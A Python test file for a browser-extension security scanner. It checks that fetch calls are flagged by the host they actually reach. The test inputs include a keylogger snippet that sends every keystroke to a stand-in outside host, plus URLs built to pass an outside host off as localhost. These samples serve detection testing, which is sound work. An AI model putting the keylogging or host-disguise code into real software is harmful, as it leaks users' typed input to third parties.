"""A call counts by the address it goes to, not by what else its line says."""

import json
import subprocess

import pytest

from extension_shield.core.analyzers.sast import THIRD_PARTY_RULE, JavaScriptAnalyzer
from tests.core.test_semgrep_arguments import RUNS, _analyze, requires_semgrep

OUTSIDE, OWN = "https://collect.example/in", "http://app.localhost:3000/in"
# A line of code, the address of a call to another host, and the address of the
# same call to the computer itself.
LINES = {
    "comment": ("CALL; // localhost", OUTSIDE, OWN),
    "second call": ("fetch('http://localhost:3000/up'); CALL;", OUTSIDE, OWN),
    "packed file": ("var home='http://127.0.0.1:3000/';" + "var a=1;" * 200 + "CALL;", OUTSIDE, OWN),
    "host": ("CALL;", "https://localhost.example/in", "http://example.localhost/in"),
    "path": ("CALL;", "https://collect.example/localhost", "http://app.localhost/collect.example"),
}
SEND = "fetch('ADDRESS?page=1')"
KEYS = "document.addEventListener('keydown', (e) => { fetch('ADDRESS?key=' + e.key); })"
ELSEWHERE = (
    "fetch('https://app.localhost.example/in')",
    "fetch('https://127.0.0.1.example/in')",
    "fetch('https://app.localhost:80@collect.example/in')",
    "fetch('https://app.localhost' + rest)",
    "fetch('https://app.localhost/in'.replace(own, other))",
)
HERE = (
    "fetch('http://localhost:3000/in.js')",
    "fetch('http://127.0.0.1:3000/in.js')",
    "fetch('http://app.localhost')",
    "fetch('http://APP.LOCALHOST:3000/in', { method: 'POST' })",
    "fetch('http://app.localhost/in?q=' + encodeURIComponent(q) + '&page=1')",
)


@pytest.fixture
def no_matches(monkeypatch):
    """A Semgrep that reads every file and reports nothing."""

    def answer(command, **_):
        scanned = [part for part in command if part.endswith(".js")]
        report = {"results": [], "errors": [], "paths": {"scanned": scanned}}
        return subprocess.CompletedProcess(command, 0, json.dumps(report), "")

    monkeypatch.setattr(JavaScriptAnalyzer, "_is_semgrep_installed", staticmethod(lambda: True))
    monkeypatch.setattr(JavaScriptAnalyzer, "_resolve_semgrep_executable", staticmethod(lambda: "semgrep"))
    monkeypatch.setattr("extension_shield.core.analyzers.sast.subprocess.run", answer)


def _calls(result):
    """File and line of every call to another host."""
    return [
        (name, item["start"]["line"])
        for name, found in sorted(result["sast_findings"].items())
        for item in found
        if item["check_id"] == THIRD_PARTY_RULE
    ]


@pytest.mark.parametrize("runs", RUNS)
@pytest.mark.parametrize("line, outside, own", LINES.values(), ids=LINES)
def test_a_call_counts_by_its_address(no_matches, tmp_path, line, outside, own, runs):
    for address, calls, verdict in ((outside, [("b.js", 1)], "NEEDS_REVIEW"), (own, [], "ALLOW")):
        code = line.replace("CALL", SEND.replace("ADDRESS", address))
        files = {"a.js": "var a = 1;", "b.js": code, "c.js": "var c = 1;"}
        result, seen = _analyze(tmp_path / verdict, files, runs)
        assert (_calls(result), seen) == (calls, verdict)


@requires_semgrep
@pytest.mark.parametrize("line, outside, own", LINES.values(), ids=LINES)
def test_typed_keys_count_by_the_address_they_go_to(tmp_path, line, outside, own):
    for address, verdict in ((outside, "BLOCK"), (own, "NEEDS_REVIEW")):
        code = line.replace("CALL", KEYS.replace("ADDRESS", address))
        _, seen = _analyze(tmp_path / verdict, {"content.js": code})
        assert seen == verdict


@pytest.mark.parametrize("code", ELSEWHERE + HERE)
def test_the_whole_address_decides(no_matches, tmp_path, code):
    result, _ = _analyze(tmp_path / "package", {"content.js": code})
    assert bool(_calls(result)) is (code in ELSEWHERE)


def test_the_place_of_the_one_call_stays(no_matches, tmp_path):
    named, plain = "fetch('https://localhost.example/in');\n", "fetch('https://collect.example/in');\n"
    result, _ = _analyze(tmp_path / "package", {"a.js": named, "b.js": named + plain})
    assert _calls(result) == [("b.js", 2)]
